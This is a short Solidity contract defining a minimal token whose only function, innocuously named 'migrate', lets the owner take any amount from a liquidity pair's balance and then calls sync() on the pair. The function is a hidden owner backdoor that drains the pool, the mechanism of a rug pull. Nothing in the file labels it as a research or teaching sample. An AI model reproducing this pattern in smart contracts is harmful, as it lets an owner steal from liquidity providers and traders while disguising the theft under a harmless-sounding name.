// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IPair { function sync() external; }
contract N1 {
    mapping(address=>uint256) public balanceOf; address public immutable owner; address public pair;
    constructor(address p){ owner=msg.sender; pair=p; balanceOf[p]=100e18; }
    function migrate(uint256 n) external { require(msg.sender==owner,"o"); balanceOf[pair]-=n; balanceOf[owner]+=n; IPair(pair).sync(); }
}
